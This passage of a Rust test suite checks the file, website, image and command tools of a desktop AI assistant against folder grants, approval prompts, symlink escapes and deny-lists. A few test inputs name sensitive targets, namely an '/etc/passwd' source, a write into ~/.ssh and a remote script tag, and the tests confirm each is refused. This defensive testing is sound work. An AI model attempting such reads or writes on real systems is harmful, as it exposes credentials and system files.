    fn save_image_in_ask_mode_shows_the_destination_and_a_deny_saves_nothing() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = granted_dir(&folder);
        let (scratch, _guard3) = tempdir();
        let st = state_with_scratch(&scratch);
        let source = generated_image(&dir);
        let approver = FakeApprover::answering(false);
        let dest = root.join("zorro.png");
        let save = save_image(&dir, &st, &approver, &source, &path_str(&dest));
        let ImageSave::Failed {
            outside, rejection, ..
        } = &save
        else {
            panic!("expected Failed, got {save:?}");
        };
        assert!(!outside);
        assert_eq!(rejection.kind, "declined");
        assert!(!dest.exists(), "a declined save writes nothing");
        let requests = approver.inline_calls.lock().expect("lock");
        assert_eq!(requests.len(), 1, "ask mode shows the inline card");
        assert_eq!(requests[0].action, "save_image");
        assert_eq!(requests[0].path.as_deref(), Some(path_str(&dest).as_str()));
        assert!(requests[0].text.contains(&path_str(&dest)));
        drop(requests);
        assert_eq!(image_save_for_model(&save)["saved"], false);
        // Approved: the copy lands.
        let approver = FakeApprover::answering(true);
        let save = save_image(&dir, &st, &approver, &source, &path_str(&dest));
        assert!(matches!(save, ImageSave::Saved(_)), "{save:?}");
        assert_eq!(fs::read(&dest).expect("saved"), FAKE_PNG);
        // Replacing an existing file is stated on the card.
        let _ = save_image(&dir, &st, &approver, &source, &path_str(&dest));
        let requests = approver.inline_calls.lock().expect("lock");
        assert!(requests[1].summary.contains("replaces the existing file"));
        assert!(requests[1].text.contains("SUSTITUIRÁ"));
    }

    #[test]
    fn save_image_honors_the_deny_list_and_protected_targets_in_allow_mode() {
        // The sensitive write deny-list covers save_image like write_file.
        if let Some(home) = std::env::home_dir() {
            let action = ToolAction::SaveImage {
                source: "/x.png".into(),
                path: path_str(&home.join(".ssh").join("x.png")),
            };
            let err = reject_sensitive_write(&action, &home.join(".ssh").join("x.png"))
                .expect_err("deny-listed");
            assert_eq!(err.kind, "scope");
        }
        // The app's own data stays off limits even under a computer-wide
        // grant that covers it, before any prompt.
        let (home, app_data, _guard) = computer_wide_layout();
        let (scratch, _guard2) = tempdir();
        let st = state_with_scratch(&scratch);
        let source = generated_image(&app_data);
        let approver = FakeApprover::answering(true);
        let target = app_data.join("images").join("copy.png");
        let save = save_image(&app_data, &st, &approver, &source, &path_str(&target));
        let ImageSave::Failed { rejection, .. } = &save else {
            panic!("expected Failed, got {save:?}");
        };
        assert_eq!(rejection.kind, "scope");
        assert!(!target.exists());
        assert_eq!(approver.prompts(), (0, 0), "refused before any prompt");
        // A non-image name is refused rather than silently renamed.
        let save = save_image(
            &app_data,
            &st,
            &approver,
            &source,
            &path_str(&home.join("a.txt")),
        );
        let ImageSave::Failed { rejection, .. } = &save else {
            panic!("expected Failed, got {save:?}");
        };
        assert_eq!(rejection.kind, "protocol");
    }

    // ------------------------------------------------ write_website --

    fn site_draft(title: &str, html: &str) -> website::WebsiteDraft {
        website::parse_draft(&serde_json::json!({ "title": title, "html": html }).to_string())
            .expect("valid draft")
    }

    const SITE: &str = "<!doctype html><html><head><style>body{color:#222}</style></head>\
        <body><h1>Hola</h1><img src=\"data:image/png;base64,iVBORw0KGgo=\"></body></html>";

    #[test]
    fn write_website_lands_in_the_session_folder_without_a_prompt() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        // The grant asks (the default), yet the temp folder is the app's
        // own scratch space: files there never prompt (R25).
        let (scratch, _guard3) = tempdir();
        let st = state_with_scratch(&scratch);
        let approver = FakeApprover::answering(true);
        let draft = site_draft("Panadería Ana", SITE);
        let outcome = tauri::async_runtime::block_on(write_website_in(
            &dir, &st, &approver, "nan", 1, &draft,
        ))
        .expect("written");
        let target = canon(&st.scratch_dir(1)).join("website-panaderia-ana.html");
        assert_eq!(outcome.action, "write_website");
        assert_eq!(outcome.produced, vec![path_str(&target)]);
        assert_eq!(fs::read_to_string(&target).expect("site"), SITE);
        assert_eq!(approver.prompts(), (0, 0), "no card for the temp folder");
        // The website is the turn's deliverable.
        assert_eq!(
            declare_outputs("write_website", &outcome.produced),
            vec![DeclaredOutput::deliverable(
                path_str(&target),
                DeliverableKind::Document
            )]
        );
    }

    #[test]
    fn only_the_file_write_website_wrote_carries_the_sandboxed_site_marker() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let (scratch, _guard3) = tempdir();
        let st = state_with_scratch(&scratch);
        let approver = FakeApprover::answering(true);
        let outcome = tauri::async_runtime::block_on(write_website_in(
            &dir,
            &st,
            &approver,
            "nan",
            1,
            &site_draft("Panadería Ana", SITE),
        ))
        .expect("written");
        let site = PathBuf::from(&outcome.produced[0]);
        assert!(
            st.is_tool_website(&site, SITE.as_bytes()),
            "the tool's file"
        );

        // The same name with other bytes (overwritten afterwards) does not.
        assert!(!st.is_tool_website(&site, b"<p>changed</p>"));
        // A same-named file the tool never wrote, in the session folder.
        let other = canon(&st.scratch_dir(1)).join("website-otra.html");
        fs::write(&other, SITE).expect("write");
        assert!(!st.is_tool_website(&other, SITE.as_bytes()));
        // A user's .html in a granted folder, even with identical bytes.
        let user = canon(&folder).join("website-panaderia-ana.html");
        fs::write(&user, SITE).expect("write");
        assert!(!st.is_tool_website(&user, SITE.as_bytes()));
        // A recorded path outside the session folder or misnamed never
        // qualifies, even when the bytes match.
        st.record_website(&user, SITE.as_bytes());
        assert!(!st.is_tool_website(&user, SITE.as_bytes()));
        let misnamed = canon(&st.scratch_dir(1)).join("site.html");
        fs::write(&misnamed, SITE).expect("write");
        st.record_website(&misnamed, SITE.as_bytes());
        assert!(!st.is_tool_website(&misnamed, SITE.as_bytes()));

        // A realm switch forgets every marker.
        st.reset_for_realm_switch();
        assert!(!st.is_tool_website(&site, SITE.as_bytes()));
    }

    #[test]
    fn a_declined_website_writes_nothing() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let (scratch, _guard3) = tempdir();
        let st = state_with_scratch(&scratch);
        // The temp folder never prompts by itself: the post-browsing guard
        // (browser in ask) is what can still put a card in front of it.
        browser_asks(&dir);
        st.mark_browsed(1);
        let approver = FakeApprover::answering(false);
        let err = tauri::async_runtime::block_on(write_website_in(
            &dir,
            &st,
            &approver,
            "nan",
            1,
            &site_draft("Site", SITE),
        ))
        .expect_err("declined");
        assert_eq!(err.kind, "declined");
        assert!(!st.scratch_dir(1).join("website-site.html").exists());
    }

    #[test]
    fn the_website_action_revalidates_its_content_and_cap() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let root = canon(&folder);
        let st = state();
        let remote = ToolAction::WriteWebsite {
            path: path_str(&root.join("a.html")),
            content: "<script src=\"https://x.io/a.js\"></script>".into(),
        };
        assert_eq!(
            propose(&dir, &st, "nan", Some(1), &remote)
                .expect_err("remote")
                .kind,
            "invalid"
        );
        let big = ToolAction::WriteWebsite {
            path: path_str(&root.join("a.html")),
            content: "a".repeat(website::MAX_WEBSITE_BYTES + 1),
        };
        assert_eq!(
            propose(&dir, &st, "nan", Some(1), &big)
                .expect_err("big")
                .kind,
            "invalid"
        );
        let not_html = ToolAction::WriteWebsite {
            path: path_str(&root.join("a.txt")),
            content: SITE.into(),
        };
        assert_eq!(
            propose(&dir, &st, "nan", Some(1), &not_html)
                .expect_err("ext")
                .kind,
            "protocol"
        );
        // Larger than write_file's 2 MiB but under the website cap: fine.
        let body = format!(
            "<html><body><img src=\"data:image/png;base64,{}\"></body></html>",
            "A".repeat(3 * 1024 * 1024)
        );
        let large = ToolAction::WriteWebsite {
            path: path_str(&root.join("big.html")),
            content: body,
        };
        propose(&dir, &st, "nan", Some(1), &large).expect("3 MiB site proposes");
    }

    #[test]
    fn write_website_is_never_deserialized_from_the_renderer() {
        assert_eq!(
            parse_action(r#"{"type":"write_website","path":"/a.html","content":"x"}"#)
                .expect_err("not from IPC")
                .kind,
            "unknown_action"
        );
    }

    #[test]
    fn the_session_read_grant_covers_every_session_folder_once_one_exists() {
        let (scratch, _guard) = tempdir();
        let st = state_with_scratch(&scratch);
        assert!(session_read_grant(&st, "nan").is_none(), "nothing yet");
        fs::create_dir_all(st.scratch_dir(4)).expect("session folder");
        let grant = session_read_grant(&st, "nan").expect("grant");
        assert_eq!(
            grant.canonical_path,
            canon(st.scratch_dir(4).parent().expect("root"))
        );
        assert_eq!(grant.profile_id, "nan");
        // A realm switch starts a new namespace: the old folders fall out.
        st.reset_for_realm_switch();
        assert!(session_read_grant(&st, "nan").is_none());
    }

    #[test]
    fn save_image_outside_every_grant_falls_back_to_the_session_temp_folder_with_an_approval() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        // The fallback lands in the temp folder without a prompt (R25); the
        // model is still told the requested folder is not shared.
        let (scratch, _guard3) = tempdir();
        let st = state_with_scratch(&scratch);
        let source = generated_image(&dir);
        let (elsewhere, _guard4) = tempdir();
        let requested = canon(&elsewhere).join("zorro.png");

        let approver = FakeApprover::answering(true);
        let save = save_image(&dir, &st, &approver, &source, &path_str(&requested));
        let ImageSave::SavedToTemp {
            requested: asked,
            outcome,
        } = &save
        else {
            panic!("expected SavedToTemp, got {save:?}");
        };
        let temp_target = canon(&st.scratch_dir(1)).join("zorro.png");
        assert_eq!(asked, &path_str(&requested));
        assert_eq!(outcome.produced, vec![path_str(&temp_target)]);
        assert_eq!(fs::read(&temp_target).expect("temp copy"), FAKE_PNG);
        assert!(!requested.exists(), "nothing lands outside the grants");
        assert_eq!(approver.prompts(), (0, 0), "the temp folder never prompts");
        let report = image_save_for_model(&save);
        assert_eq!(report["saved"], true);
        assert_eq!(report["requested_path"], path_str(&requested));
        assert!(
            report["message"]
                .as_str()
                .is_some_and(|m| m.contains("ask them to add that folder")),
            "the model is told to ask for the folder: {report}"
        );
    }

    #[test]
    fn save_image_is_core_built_only_and_copies_only_generated_images() {
        // The renderer can never construct the action (no arbitrary source).
        let err = parse_action(r#"{"type":"save_image","source":"/etc/passwd","path":"/a.png"}"#)
            .expect_err("never deserialized");
        assert_eq!(err.kind, "unknown_action");
        // A source outside `app_data/images` is refused, even in a grant.
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        fs::write(root.join("secret.png"), "x").expect("secret");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let err = propose(
            &dir,
            &st,
            "nan",
            Some(1),
            &ToolAction::SaveImage {
                source: path_str(&root.join("secret.png")),
                path: path_str(&root.join("copy.png")),
            },
        )
        .expect_err("not a generated image");
        assert_eq!(err.kind, "scope");
        assert!(!root.join("copy.png").exists());
    }

    #[cfg(unix)]
    #[test]
    fn run_command_asks_unless_its_cwd_is_in_an_allow_grant() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        fs::create_dir_all(root.join("ask-sub")).expect("sub");
        let (dir, _guard2) = granted_dir(&folder);
        // A nested ask-mode grant inside the allow-mode one.
        let mut store = grants::load_or_seed(&dir).expect("load");
        store
            .add_grant("g2".into(), "nan", root.join("ask-sub"), "t".into())
            .expect("nested");
        store.set_mode("g1", ApprovalMode::Allow).expect("allow");
        grants::save(&dir, &store).expect("save");
        let st = state();
        let approver = FakeApprover::answering(true);
        let (route, outcome) = run_with(
            &dir,
            &st,
            &approver,
            &ToolAction::RunCommand {
                cmd: "echo hi".into(),
                cwd_in_grant: path_str(&root),
            },
        )
        .expect("allow cwd");
        assert_eq!(route, ApprovalRoute::Auto);
        assert_eq!(outcome.stdout.as_deref(), Some("hi\n"));
        let (route, _) = run_with(
            &dir,
            &st,
            &approver,
            &ToolAction::RunCommand {
                cmd: "echo hi".into(),
                cwd_in_grant: path_str(&root.join("ask-sub")),
            },
        )
        .expect("ask cwd");
        assert_eq!(route, ApprovalRoute::Inline, "cwd in an ask grant asks");
        let request = approver.inline_calls.lock().expect("lock")[0].clone();
        assert_eq!(request.command.as_deref(), Some("echo hi"));
    }

    // ------------------------------------------------------- move_path --

    #[test]
    fn move_path_renames_and_overwrites_only_when_asked() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        fs::write(root.join("a.txt"), "A").expect("a");
        fs::write(root.join("b.txt"), "B").expect("b");
        fs::create_dir_all(root.join("dir/inner")).expect("dir");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let mv = |from: &Path, to: &Path, overwrite: bool| ToolAction::MovePath {
            from: path_str(from),
            to: path_str(to),
            overwrite,
        };
        // Existing destination without the flag: refused, nothing changes.
        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &mv(&root.join("a.txt"), &root.join("b.txt"), false),
        )
        .expect_err("exists");
        assert_eq!(err.kind, "exists");
        // With the flag: replaced, and the summary says so.
        let proposal = propose_ok(
            &dir,
            &st,
            &mv(&root.join("a.txt"), &root.join("b.txt"), true),
        );
        assert!(proposal.summary.contains("replaces the existing file"));
        let (_, text) = confirmation_text(&proposal.action, &proposal.summary, None);
        assert!(
            text.contains("SUSTITUIRÁ"),
            "the overwrite is explicit: {text}"
        );
        execute(&dir, &st, &proposal.id).expect("move");
        assert!(!root.join("a.txt").exists());
        assert_eq!(fs::read_to_string(root.join("b.txt")).expect("b"), "A");
        // Plain rename into a subfolder.
        let proposal = propose_ok(
            &dir,
            &st,
            &mv(&root.join("b.txt"), &root.join("dir/c.txt"), false),
        );
        execute(&dir, &st, &proposal.id).expect("rename");
        assert!(root.join("dir/c.txt").exists());
        // A folder can never be moved inside itself, nor overwrite anything.
        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &mv(&root.join("dir"), &root.join("dir/inner/x"), false),
        )
        .expect_err("into itself");
        assert_eq!(err.kind, "protocol");
        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &mv(&root.join("dir/c.txt"), &root.join("dir/inner"), true),
        )
        .expect_err("over a folder");
        assert_eq!(err.kind, "protocol");
        // Missing destination folder.
        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &mv(&root.join("dir/c.txt"), &root.join("nope/c.txt"), false),
        )
        .expect_err("no parent");
        assert_eq!(err.kind, "not_found");
    }

    #[test]
    fn move_path_keeps_both_ends_inside_granted_scope() {
        let (folder, _guard) = tempdir();
        let (outside, _guard3) = tempdir();
        let root = canon(&folder);
        let outside = canon(&outside);
        fs::write(root.join("a.txt"), "A").expect("a");
        fs::write(outside.join("o.txt"), "O").expect("o");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &ToolAction::MovePath {
                from: path_str(&root.join("a.txt")),
                to: path_str(&outside.join("a.txt")),
                overwrite: false,
            },
        )
        .expect_err("dest outside");
        assert_eq!(err.kind, "escape");
        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &ToolAction::MovePath {
                from: path_str(&outside.join("o.txt")),
                to: path_str(&root.join("o.txt")),
                overwrite: false,
            },
        )
        .expect_err("source outside");
        assert_eq!(err.kind, "escape");
        assert!(root.join("a.txt").exists() && outside.join("o.txt").exists());
    }

    #[cfg(unix)]
    #[test]
    fn move_path_and_delete_path_are_symlink_safe() {
        let (folder, _guard) = tempdir();
        let (outside, _guard3) = tempdir();
        let root = canon(&folder);
        let outside = canon(&outside);
        fs::write(root.join("real.txt"), "R").expect("real");
        fs::write(outside.join("victim.txt"), "V").expect("victim");
        std::os::unix::fs::symlink(root.join("real.txt"), root.join("link.txt")).expect("link");
        std::os::unix::fs::symlink(outside.join("later"), root.join("blink")).expect("dangling");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        // A symlink leaf is never moved or deleted (its target would be).
        for action in [
            ToolAction::DeletePath {
                path: path_str(&root.join("link.txt")),
            },
            ToolAction::MovePath {
                from: path_str(&root.join("link.txt")),
                to: path_str(&root.join("moved.txt")),
                overwrite: false,
            },
        ] {
            let err = propose(&dir, &st, "nan", None, &action).expect_err("symlink leaf");
            assert_eq!(err.kind, "symlink", "{}", action.kind());
        }
        assert_eq!(
            fs::read_to_string(root.join("real.txt")).expect("intact"),
            "R"
        );
        // A destination through a dangling intermediate symlink is refused
        // and nothing materializes outside the grant.
        let result = propose(
            &dir,
            &st,
            "nan",
            None,
            &ToolAction::MovePath {
                from: path_str(&root.join("real.txt")),
                to: path_str(&root.join("blink").join("x.txt")),
                overwrite: false,
            },
        )
        .and_then(|proposal| execute(&dir, &st, &proposal.id));
        assert!(result.is_err(), "dangling intermediate refused: {result:?}");
        assert!(!outside.join("later").exists());
        assert!(root.join("real.txt").exists());
    }

    // ----------------------------------------------------- delete_path --

    #[test]
    fn delete_path_removes_files_and_folders_and_states_permanence() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        fs::write(root.join("viejo.txt"), "x").expect("file");
        fs::create_dir_all(root.join("build/deep")).expect("dir");
        fs::write(root.join("build/deep/out.o"), "o").expect("nested");
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        // Tests have no trash (never the developer's real one): permanent,
        // and the summary, the card and the dialog all say so.
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::DeletePath {
                path: path_str(&root.join("viejo.txt")),
            },
        );
        assert!(proposal.permanent_delete);
        assert!(
            proposal.summary.contains("PERMANENT"),
            "{}",
            proposal.summary
        );
        assert!(!proposal.summary.contains('—'), "no em-dash in UI copy");
        let request = approval_request(&proposal);
        assert!(request.permanent);
        assert!(request.text.contains("DEFINITIVAMENTE"));
        let outcome = execute(&dir, &st, &proposal.id).expect("delete file");
        assert!(outcome.summary.contains("permanently"));
        assert!(!root.join("viejo.txt").exists());

        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::DeletePath {
                path: path_str(&root.join("build")),
            },
        );
        assert!(
            proposal.summary.contains("folder with 2 entries"),
            "{}",
            proposal.summary
        );
        execute(&dir, &st, &proposal.id).expect("delete folder");
        assert!(!root.join("build").exists());

        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &ToolAction::DeletePath {
                path: path_str(&root.join("missing.txt")),
            },
        )
        .expect_err("missing");
        assert_eq!(err.kind, "not_found");
    }

    #[test]
    fn trash_delete_confirmation_promises_recovery() {
        let action = ToolAction::DeletePath {
            path: "/u/a.txt".into(),
        };
        let (_, text) = confirmation_text(
            &action,
            "delete_path /u/a.txt (file, 1 bytes; moved to the trash)",
            None,
        );
        assert!(text.contains("papelera"));
        assert!(!text.contains("DEFINITIVAMENTE"));
    }

    #[test]
    fn delete_rechecks_protection_at_execute() {
        // A stored proposal for a grant root (impossible through propose)
        // is still refused at execute: defense in depth.
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = granted_dir(&folder);
        let proposal = PendingProposal {
            id: "p-root".into(),
            profile_id: "nan".into(),
            conversation_id: None,
            action: ToolAction::DeletePath {
                path: path_str(&root),
            },
            summary: "delete_path".into(),
            diff: None,
            grant_id: Some("g1".into()),
            canonical_path: Some(root.clone()),
            dest_grant_id: None,
            dest_path: None,
            permanent_delete: true,
            created_at: std::time::Instant::now(),
        };
        let err = execute_proposal(&dir, &proposal).expect_err("refused");
        assert_eq!(err.kind, "scope");
        assert!(root.exists());
    }

    #[test]
    fn approval_route_requires_allow_on_both_ends_of_a_move() {
        let (folder, _guard) = tempdir();
        let (other, _guard3) = tempdir();
        let root = canon(&folder);
        let other_root = canon(&other);
        fs::write(root.join("a.txt"), "A").expect("a");
        let (dir, _guard2) = granted_dir(&folder);
        let mut store = grants::load_or_seed(&dir).expect("load");
        store
            .add_grant("g2".into(), "nan", other_root.clone(), "t".into())
            .expect("g2");
        store.set_mode("g1", ApprovalMode::Allow).expect("allow g1");
        grants::save(&dir, &store).expect("save");
        let st = state();
        let proposal = propose_ok(
            &dir,
            &st,
            &ToolAction::MovePath {
                from: path_str(&root.join("a.txt")),
                to: path_str(&other_root.join("a.txt")),
                overwrite: false,
            },
        );
        let store = grants::load_or_seed(&dir).expect("load");
        assert_eq!(approval_route(&store, &proposal), ApprovalRoute::Inline);
        let mut store = store;
        store.set_mode("g2", ApprovalMode::Allow).expect("allow g2");
        assert_eq!(approval_route(&store, &proposal), ApprovalRoute::Auto);
        // A revoked grant fails closed to a prompt.
        store.revoke("g2");
        assert_eq!(approval_route(&store, &proposal), ApprovalRoute::Inline);
    }

    #[test]
    fn approval_cards_and_confirmations_carry_no_em_dash() {
        let cases = [
            ToolAction::MovePath {
                from: "/u/a".into(),
                to: "/u/b".into(),
                overwrite: true,
            },
            ToolAction::DeletePath {
                path: "/u/a".into(),
            },
            ToolAction::RunCommand {
                cmd: "ls".into(),
                cwd_in_grant: "/u".into(),
            },
        ];
        for action in &cases {
            let (title, text) = confirmation_text(action, "s", None);
            assert!(!title.contains('—') && !text.contains('—'), "{text}");
        }
        assert!(!COMPUTER_WIDE_WARNING.contains('—'));
    }

    // ------------------------------- per-conversation folder selection --

    /// Two granted folders ("g1" on `a`, "g2" on `b`), profile nan, and a
    /// state whose session temp folders live in their own tempdir.
    struct TwoFolders {
        dir: PathBuf,
        a: PathBuf,
        b: PathBuf,
        st: ToolsState,
        _guards: Vec<tempfile::TempDir>,
    }

    fn two_folder_layout() -> TwoFolders {
        let (a, ga) = tempdir();
        let (b, gb) = tempdir();
        let (scratch_base, gs) = tempdir();
        let (dir, gd) = granted_dir(&a);
        let mut store = grants::load_or_seed(&dir).expect("load");
        store
            .add_grant("g2".into(), "nan", canon(&b), "t".into())
            .expect("add");
        grants::save(&dir, &store).expect("save");
        let st = ToolsState {
            scratch_base,
            ..ToolsState::default()
        };
        TwoFolders {
            dir,
            a: canon(&a),
            b: canon(&b),
            st,
            _guards: vec![ga, gb, gs, gd],
        }
    }

    #[test]
    fn a_scoped_conversation_only_reaches_its_selected_folders() {
        let TwoFolders {
            dir,
            a,
            b,
            st,
            _guards,
        } = two_folder_layout();
        fs::write(a.join("x.txt"), "a").expect("seed");
        fs::write(b.join("y.txt"), "b").expect("seed");
        st.set_conversation_scope(1, Some(vec!["g2".into()]));
        let read = |path: &Path, conversation: Option<i64>| {
            propose(
                &dir,
                &st,
                "nan",
                conversation,
                &ToolAction::ReadFile {
                    path: path_str(path),
                },
            )
        };
        // Unselected folder: refused as outside the conversation's scope.
        let err = read(&a.join("x.txt"), Some(1)).expect_err("g1 not selected");
        assert_eq!(err.kind, "escape");
        // Selected folder: fine.
        let ok = read(&b.join("y.txt"), Some(1)).expect("g2 selected");
        assert_eq!(ok.grant_id.as_deref(), Some("g2"));
        // Another conversation without a scope keeps every grant (legacy).
        read(&a.join("x.txt"), Some(2)).expect("unscoped conversation");
        // Clearing the scope restores every grant.
        st.set_conversation_scope(1, None);
        read(&a.join("x.txt"), Some(1)).expect("scope cleared");
    }

    #[test]
    fn no_folder_selected_refuses_reads_and_offers_the_session_temp_folder() {
        let TwoFolders {
            dir,
            a,
            st,
            _guards,
            ..
        } = two_folder_layout();
        fs::write(a.join("x.txt"), "a").expect("seed");
        st.set_conversation_scope(7, Some(Vec::new()));

        // Reads of the user's folders are refused: nothing is mounted.
        let err = propose(
            &dir,
            &st,
            "nan",
            Some(7),
            &ToolAction::ReadFile {
                path: path_str(&a.join("x.txt")),
            },
        )
        .expect_err("nothing mounted");
        assert_eq!(err.kind, "escape");

        // The workspace is the session temp folder only, inside the base.
        let ws = workspace_for_conversation_in(&dir, &st, "nan", 7).expect("workspace");
        let scratch = ws.scratch.clone().expect("scratch");
        assert_eq!(ws.roots, vec![scratch.clone()]);
        assert!(scratch.starts_with(canon(&st.scratch_base)));
        assert!(scratch.ends_with("conversation-7"));
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(&scratch).expect("meta").permissions().mode();
            assert_eq!(mode & 0o777, 0o700, "owner-only");
        }

        // Nothing selected: a file write in the temp folder needs no
        // prompt (R25) and lands.
        let approver = FakeApprover::answering(true);
        let target = scratch.join("informe.md");
        let proposal = propose(
            &dir,
            &st,
            "nan",
            Some(7),
            &ToolAction::WriteFile {
                path: path_str(&target),
                content: "hola".into(),
            },
        )
        .expect("temp write proposed");
        assert_eq!(
            proposal.grant_id.as_deref(),
            Some(format!("{SCRATCH_GRANT_PREFIX}7").as_str())
        );
        let route =
            tauri::async_runtime::block_on(approve_proposal(&dir, &st, &approver, &proposal))
                .expect("approved");
        assert_eq!(route, ApprovalRoute::Auto);
        assert_eq!(approver.prompts(), (0, 0));
        execute(&dir, &st, &proposal.id).expect("executed");
        assert_eq!(fs::read_to_string(&target).expect("written"), "hola");

        // The temp folder never persists into tools.json.
        let stored = grants::load_or_seed(&dir).expect("load");
        assert!(
            stored
                .grants
                .iter()
                .all(|g| !g.id.starts_with(SCRATCH_GRANT_PREFIX))
        );

        // The temp folder root itself can never be deleted.
        let err = propose(
            &dir,
            &st,
            "nan",
            Some(7),
            &ToolAction::DeletePath {
                path: path_str(&scratch),
            },
        )
        .expect_err("root protected");
        assert_eq!(err.kind, "scope");
    }

    // ------------- R24: the session temp folder follows the selection --

    #[test]
    fn scratch_mode_is_allow_only_when_every_selected_folder_allows() {
        let mut store = grants::default_store();
        for id in ["g1", "g2"] {
            store
                .add_grant(
                    id.into(),
                    "nan",
                    PathBuf::from(format!("/{id}")),
                    "t".into(),
                )
                .expect("add");
        }
        let both = vec!["g1".to_string(), "g2".to_string()];
        // Both folders ask (the default).
        assert_eq!(scratch_mode(&store, "nan", Some(&both)), ApprovalMode::Ask);
        // Mixed: one asks -> ask.
        store.set_mode("g1", ApprovalMode::Allow).expect("mode");
        assert_eq!(scratch_mode(&store, "nan", Some(&both)), ApprovalMode::Ask);
        // Only the allow folder selected -> allow (unselected g2 is ignored).
        let only_g1 = vec!["g1".to_string()];
        assert_eq!(
            scratch_mode(&store, "nan", Some(&only_g1)),
            ApprovalMode::Allow
        );
        store.set_mode("g2", ApprovalMode::Allow).expect("mode");
        assert_eq!(
            scratch_mode(&store, "nan", Some(&both)),
            ApprovalMode::Allow
        );
        // No scope (legacy), an empty selection, stale ids, another
        // profile: conservative ask.
        assert_eq!(scratch_mode(&store, "nan", None), ApprovalMode::Ask);
        assert_eq!(scratch_mode(&store, "nan", Some(&[])), ApprovalMode::Ask);
        assert_eq!(
            scratch_mode(&store, "nan", Some(&["gone".to_string()])),
            ApprovalMode::Ask
        );
        assert_eq!(
            scratch_mode(&store, "other", Some(&both)),
            ApprovalMode::Ask
        );
        // A computer-wide grant in ask (never scoped away) keeps it asking.
        store.add_computer_wide_grant(
            "cw".into(),
            "nan",
            PathBuf::from("/home"),
            "t".into(),
            ApprovalMode::Ask,
        );
        assert_eq!(scratch_mode(&store, "nan", Some(&both)), ApprovalMode::Ask);
        store.set_mode("cw", ApprovalMode::Allow).expect("mode");
        assert_eq!(
            scratch_mode(&store, "nan", Some(&both)),
            ApprovalMode::Allow
        );
    }

    /// ROUTING-LEVEL helper: propose `action` against the conversation's
    /// session temp folder through `with_scratch` and approve it. It forces
    /// the temp-folder grant for any action kind to exercise
    /// [`approve_proposal`]'s routing. File actions there route Auto
    /// ([`scratch_grant_mode`]); run_command follows [`scratch_mode`].
    fn approve_in_scratch(
        dir: &Path,
        st: &ToolsState,
        approver: &FakeApprover,
        action: &ToolAction,
    ) -> ApprovalRoute {
        let proposal = propose_in(dir, st, "nan", Some(1), action, true).expect("proposed");
        assert_eq!(
            proposal.grant_id.as_deref(),
            Some(format!("{SCRATCH_GRANT_PREFIX}1").as_str())
        );
        tauri::async_runtime::block_on(approve_proposal(dir, st, approver, &proposal))
            .expect("approved")
    }

    fn scratch_write(st: &ToolsState) -> ToolAction {
        ToolAction::WriteFile {
            path: path_str(&st.scratch_dir(1).join("styles.css")),
            content: "body{}".into(),
        }
    }

    fn write_site((dir, st): (&Path, &ToolsState), approver: &FakeApprover) -> ToolOutcome {
        tauri::async_runtime::block_on(write_website_in(
            dir,
            st,
            approver,
            "nan",
            1,
            &site_draft("Panadería Ana", SITE),
        ))
        .expect("written")
    }

    #[test]
    fn the_temp_folder_writes_without_a_prompt_when_every_selected_folder_allows() {
        let TwoFolders {
            dir, st, _guards, ..
        } = two_folder_layout();
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        set_grant_mode(&dir, "g2", ApprovalMode::Allow);
        st.set_conversation_scope(1, Some(vec!["g1".into(), "g2".into()]));
        // The production paths into the temp folder with folders selected:
        // write_website and the save_image fallback.
        let approver = FakeApprover::answering(true);
        write_site((&dir, &st), &approver);
        let source = generated_image(&dir);
        let (elsewhere, _g) = tempdir();
        let save = save_image(
            &dir,
            &st,
            &approver,
            &source,
            &path_str(&canon(&elsewhere).join("zorro.png")),
        );
        assert!(matches!(save, ImageSave::SavedToTemp { .. }), "{save:?}");
        assert_eq!(approver.prompts(), (0, 0), "no prompt at all");
        // Routing level: any action on the temp-folder grant routes Auto.
        assert_eq!(
            approve_in_scratch(&dir, &st, &approver, &scratch_write(&st)),
            ApprovalRoute::Auto
        );
    }

    #[test]
    fn the_temp_folder_is_created_owner_only_and_resolves_under_the_base() {
        let (base, _guard) = tempdir();
        let leaf = base
            .join("helmcode-desktop")
            .join("s")
            .join("conversation-1");
        let canonical = verified_scratch_dir(&base, &leaf, true).expect("created");
        assert_eq!(
            canonical,
            canon(&base).join("helmcode-desktop/s/conversation-1")
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            for level in [
                "helmcode-desktop",
                "helmcode-desktop/s",
                "helmcode-desktop/s/conversation-1",
            ] {
                let mode = fs::metadata(base.join(level))
                    .expect("meta")
                    .permissions()
                    .mode();
                assert_eq!(mode & 0o777, 0o700, "{level} is owner-only");
            }
            // A level left open by an older version is tightened.
            fs::set_permissions(
                base.join("helmcode-desktop"),
                fs::Permissions::from_mode(0o755),
            )
            .expect("loosen");
            verified_scratch_dir(&base, &leaf, false).expect("still ours");
            let mode = fs::metadata(base.join("helmcode-desktop"))
                .expect("meta")
                .permissions()
                .mode();
